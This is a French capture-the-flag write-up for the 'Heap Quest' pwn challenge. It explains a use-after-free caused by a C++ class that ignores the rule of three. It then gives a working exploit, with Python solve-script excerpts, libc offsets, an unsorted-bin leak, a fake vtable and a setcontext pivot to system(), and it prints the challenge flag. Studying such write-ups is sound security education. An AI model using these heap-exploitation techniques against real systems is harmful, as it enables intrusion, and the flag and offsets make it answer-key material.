# Heap Quest — Pwn (dynamic)

- **ID :** 57
- **Catégorie :** pwn
- **Type :** dynamic (500 pts)
- **Auteur :** Al-Wasmo
- **Service :** `nc pwn-heapquest.challenges.bsides.shellmates.club 11406`
- **Fichiers fournis :** `dist.zip` (`chall`, `main.cpp`, `libc.so.6`, `libstdc++.so.6`, `libm.so.6`, `libgcc_s.so.1`, `ld-linux-x86-64.so.2`)
- **Flag :** `shellmates{l4rg3b1n_gr3w_th3_p4rty_0n_4_h34p_qu3st}`

## 1. Contexte et énoncé

> Recruit your heroes, collect your loot chests, and lead the party to glory.
> The appraiser only works on copies. Hope your chests follow the rule of three.

Le service est un petit RPG en C++ : on peut recruter jusqu'à 8 héros
(Warrior, Mage, Archer), les renommer, afficher leur nom, les faire attaquer,
et gérer jusqu'à 16 « coffres » (`Chest`) contenant des octets.

L'énoncé donne deux indices :

- **« The appraiser only works on copies »** : la fonction d'expertise
  (`appraise`) travaille sur une **copie** du coffre ;
- **« Hope your chests follow the rule of three »** : la *règle de trois* en
  C++ consiste à définir constructeur de copie, opérateur d'affectation et
  destructeur quand une classe gère une ressource brute. Ici, la classe
  `Chest` possède un pointeur brut mais viole cette règle.

La libc fournie est **glibc 2.39** (`Ubuntu GLIBC 2.39-0ubuntu8.9`), avec les
protections modernes (PIE, full RELRO, NX, canary, tcache et safe-linking).

## 2. Analyse de la source

### Les classes

```cpp
class Hero {
public:
    std::string name;
    int hp;
    Hero(const char *n, size_t len, int h) : name(n, len), hp(h) {}
    virtual void attack() = 0;
    virtual ~Hero() {}
};

class Chest {
public:
    char  *items = nullptr;
    size_t size  = 0;
    ~Chest() { delete[] items; }
};
```

`Chest` n'a **pas** de constructeur de copie explicite. Le compilateur génère
donc un constructeur de copie par défaut qui recopie simplement `items` et
`size` (copie superficielle).

### La faille : `appraise(Chest c)`

```cpp
void appraise(Chest c) {
    unsigned long gold = 0;
    for (size_t i = 0; i < c.size; i++)
        gold += (unsigned char)c.items[i];
    printf("The appraiser says this chest is worth %lu gold.\n", gold);
}

void appraise_chest() {
    long idx = get_chest();
    if (idx < 0) return;
    appraise(chests[idx]);   // <-- copie par valeur
}
```

Quand on appelle `appraise_chest()` :

1. `Chest` est passé **par valeur** : une copie `c` est créée avec le même
   pointeur `items` que `chests[idx]`.
2. À la fin de l'appel, le destructeur `~Chest()` de la copie exécute
   `delete[] c.items`.
3. Le buffer est donc libéré, **mais `chests[idx].items` n'est jamais remis à
   `NULL`**.

Le désassemblage de `appraise_chest()` le confirme : après le calcul de la
somme, il charge le pointeur copié et appelle `operator delete[]` sur celui-ci,
sans toucher à `chests[idx]`.

On a donc une **use-after-free** : `chests[idx]` continue de pointer vers une
zone libérée. Les options `open_chest` (lecture) et `fill_chest` (écriture)
agissent toujours sur ce pointeur mort.

### Les héros

Les héros sont des objets polymorphiques :

- taille de l'objet `Hero` : `0x30` octets (allocation `new` de `0x30` →
  chunk de `0x40`) ;
- à l'offset `0x00` : le **vptr** (pointeur vers la vtable, par exemple
  `vtable for Warrior + 0x10`) ;
- à l'offset `0x08` : l'objet `std::string name` (pointeur, longueur, buffer
  SSO) ;
- à l'offset `0x28` : `int hp`.

Pour un nom court (≤ 15 caractères), libstdc++ utilise la *Small String
Optimization* (SSO) : le pointeur de la chaîne pointe à l'intérieur de
l'objet, à `hero + 0x18`.

L'option `attack` fait un appel virtuel :

```asm
mov  rdi, rax        ; rdi = pointeur du héros
mov  rax, [rax]      ; rax = vptr
call [rax]           ; appelle la première entrée de la vtable
```

Si on contrôle le contenu de l'objet `Hero`, on contrôle donc `vptr` et la
fonction appelée.

## 3. Stratégie d'exploitation

Le plan se déroule en trois fuites/étapes.

### Étape 1 — Fuite libc avec l'unsorted bin

Les coffres ont une taille imposée entre `0x410` et `0x800`. Une allocation de
`0x410` donne un chunk de taille `0x420`, trop grand pour le tcache
(max `0x410`) : à la libération, il part dans l'**unsorted bin**.

Piège classique : si ce chunk est le dernier alloué, il est adjacent au *top
chunk* et `free` le fusionne avec le top (pas de pointeurs d'unsorted bin).
On alloue donc d'abord :

- `chest 0` de taille `0x410` (la cible) ;
- `chest 1` de taille `0x410` (un garde-fou qui reste alloué).

Puis on appelle `appraise(chest 0)` : le chunk de chest 0 est libéré dans
l'unsorted bin sans être fusionné avec le top. Ses deux premiers qwords
contiennent alors `fd` et `bk`, qui valent tous les deux :

```text
adresse de l'unsorted bin = libc_base + 0x204b20
```

`open_chest(0)` sur le pointeur UAF révèle ces pointeurs :

```text
leak1[:32] = 206b2a250b7f0000 206b2a250b7f0000 ...
q0, q1     = 0x7f0b252a6b20 0x7f0b252a6b20
libc_base  = q0 - 0x204b20 = 0x7f0b250a2000
```

On connaît maintenant la base de la libc.

### Étape 2 — Le héros réutilise le chunk libéré : fuites PIE et heap

On recrute un héros (par exemple un Warrior nommé `AAAA`, longueur 4).
L'allocation de l'objet `Hero` demande `0x30` octets (chunk `0x40`). Le
malloc va découper le chunk libéré de taille `0x420` (présent dans
l'unsorted bin) et retourner son début : **l'objet `Hero` est placé exactement
à l'adresse de `chests[0].items`**.

Comme `chests[0].items` pointe toujours dessus, `open_chest(0)` lit désormais
l'objet `Hero` :

```text
leak2[:0x60] =
  offset 0x00 : vptr        = base_PIE + 0x5c18   (vtable for Warrior + 0x10)
  offset 0x08 : ptr chaîne  = hero + 0x18         (SSO)
  offset 0x10 : longueur    = 4
  offset 0x18 : "AAAA"
  offset 0x28 : hp          = 0x78
  offset 0x40 : party->members[0] = hero
```

On en déduit :

- `pie_base = vptr - 0x5c18` ;
- `hero = ptr_chaine - 0x18`.

En plus de la base PIE, on obtient l'adresse exacte de l'objet dans le tas :
on pourra construire un faux vtable et un contexte à des adresses connues.

**Détail important :** le fichier `0x410` octets de `chest 0` couvre non
seulement le chunk du héros (0x40 octets) mais aussi le chunk suivant, qui est
le tableau interne du `std::vector<Hero *> party->members`. Ce tableau se
trouve à `hero + 0x40` et contient le pointeur vers le héros. Quand on
écrasera tout le buffer avec `fill_chest`, il faudra donc réécrire `hero` à
l'offset `0x40` pour ne pas casser `get_hero()`.

### Étape 3 — Détournement du vptr et `setcontext`

On prépare un payload de `0x410` octets écrit à l'adresse `hero` via
`fill_chest(0)` :

1. **Faux vtable** : à `hero + 0x300`, on place l'adresse de `setcontext`
   (`libc_base + 0x4a960`). À l'offset 0 de l'objet, on met
   `vptr = hero + 0x300`.
2. **Préservation du vecteur** : à l'offset `0x40`, on remet `hero`.
3. **ucontext** : `setcontext` est appelé avec `rdi = hero` et lit ses champs
   à des offsets fixes dans la structure `ucontext_t` :
   - `+0x68` : `rdi` (futur premier argument) → `hero + 0x380` ;
   - `+0xa0` : `rsp` (nouvelle pile) → `hero + 0x288` ;
   - `+0xa8` : `rip` (nouvelle instruction) → `system` ;
   - `+0xe0` : pointeur vers une zone `fpstate` lisible → `hero + 0x180` ;
   - `+0x1c0` : valeur `mxcsr` valide → `0x1f80`.
4. **Commande** : à `hero + 0x380`, on écrit `"cat flag.txt\0"`.
5. **Adresse de retour** : à `hero + 0x288`, on place `_exit` (ou `exit`).

Ensuite, on choisit l'option 4 (`Attack`) et l'index 0 :

```text
attack() :
  rdi = hero
  rax = [hero]        = hero + 0x300
  call [rax]          = setcontext(rdi = hero)
```

`setcontext` restaure les registres depuis notre `ucontext`, saute sur
`system` avec `rdi = "cat flag.txt"`, qui affiche le flag. Le retour de
`system` part vers `_exit` pour terminer proprement.

### Astuce d'alignement de pile

Avec `rsp = hero + 0x280`, le premier essai plantait à l'intérieur de
`system`, sur une instruction `movaps %xmm0, 0x50(%rsp)`. La cause :
l'ABI x86-64 attend `rsp % 16 == 8` à l'entrée d'une fonction (car un `call`
empile une adresse de retour de 8 octets). En sautant à `system` via
`setcontext`/`ret`, on doit donc choisir une adresse de pile congrue à 8
modulo 16. On prend `hero + 0x288` (0x288 % 16 = 8), et ça passe.

## 4. Exploit complet et exécution

Le script exploitable est dans `challenges/pwn/heap-quest/solve.py`.

Extrait des parties clés :

```python
# 1. Deux coffres de 0x410, le second sert de garde-fou
new_chest(p, 0, 0x410)
new_chest(p, 1, 0x410)

# 2. UAF + unsorted bin leak
appraise(p, 0)
leak = open_chest(p, 0, 0x410)
libc_base = u64(leak[0:8]) - 0x204b20

# 3. Le héros réutilise le chunk libéré
recruit(p, 1, b'AAAA')
leak2 = open_chest(p, 0, 0x410)
pie_base = u64(leak2[0x00:0x08]) - 0x5c18
hero     = u64(leak2[0x08:0x10]) - 0x18

# 4. Payload : faux vtable + ucontext
payload = bytearray(0x410)
q(0x00, hero + 0x300)                  # vptr -> faux vtable
q(0x40, hero)                          # party->members[0]
q(0x68, hero + 0x380)                  # rdi = "cat flag.txt"
q(0xa0, hero + 0x288)                  # rsp aligné (8 mod 16)
q(0xa8, libc_base + 0x58750)           # rip = system
q(0xe0, hero + 0x180)                  # fpstate
payload[0x1c0:0x1c4] = p32(0x1f80)     # mxcsr
q(0x288, libc_base + 0xee300)          # retour : _exit
q(0x300, libc_base + 0x4a960)          # setcontext
payload[0x380:0x380+12] = b'cat flag.txt\x00'

fill_chest(p, 0, bytes(payload), 0x410)
# option 4, héros 0 -> attack()
```

Test en local puis contre le service distant :

```text
$ python3 solve.py pwn-heapquest.challenges.bsides.shellmates.club:11406
[+] Opening connection to pwn-heapquest... on port 11406: Done
[*] libc leak = 0x7f09f8c4ab20 -> libc_base = 0x7f09f8a46000
[*] vptr=0x55e4aee3ec18 pie_base=0x55e4aee39000 sso_ptr=0x55e4aee522e8 hero=0x55e4aee522d0
shellmates{l4rg3b1n_gr3w_th3_p4rty_0n_4_h34p_qu3st}
```

## 5. Pourquoi ça marche — et erreurs classiques

1. **Règle de trois violée** : `Chest` possède un pointeur libéré dans son
   destructeur mais autorise la copie par défaut. Passer un objet par valeur
   sans constructeur de copie profond conduit à un double propriétaire du
   pointeur, donc à un `free` prématuré (UAF).
2. **Toujours penser au garde-fou** : libérer le dernier chunk alloué le
   fusionne avec le top chunk ; on n'obtient alors aucun pointeur de
   `main_arena`. Allouer un chunk après la cible est indispensable pour le
   leak unsorted bin.
3. **Le chunk libéré peut être réutilisé par de petites allocations** : un
   chunk de `0x420` dans l'unsorted bin est découpé pour servir un objet
   `Hero` de `0x40`, ce qui crée un chevauchement entre le coffre fantôme et
   l'objet C++.
4. **Ne pas oublier le vecteur** : le buffer du coffre chevauche aussi le
   tableau interne de `party->members` ; sans réécrire `hero` à l'offset
   `0x40`, `get_hero()` renverrait un pointeur invalide.
5. **Contrôler `vptr` ne suffit pas** : comme `rdi` vaut le pointeur du héros
   à l'appel virtuel, on utilise `setcontext` comme « pivot » pour charger
   `rdi`/`rsp`/`rip` depuis une structure que l'on contrôle entièrement.
6. **Alignement de pile (`movaps`)** : les instructions SSE exigent un
   alignement 16 octets. Un plantage sur `movaps %xmm0, 0x50(%rsp)` dans
   `system` est le symptôme classique d'un `rsp` mal aligné ; il faut
   `rsp % 16 == 8` à l'entrée de la fonction.
7. **Retour propre** : renvoyer vers `exit` peut déclencher une vérification
   de cohérence du tas (que notre débordement a corrompu) et afficher un
   message d'erreur après le flag ; utiliser `_exit` évite tout nettoyage.

Flag final :

```text
shellmates{l4rg3b1n_gr3w_th3_p4rty_0n_4_h34p_qu3st}
```
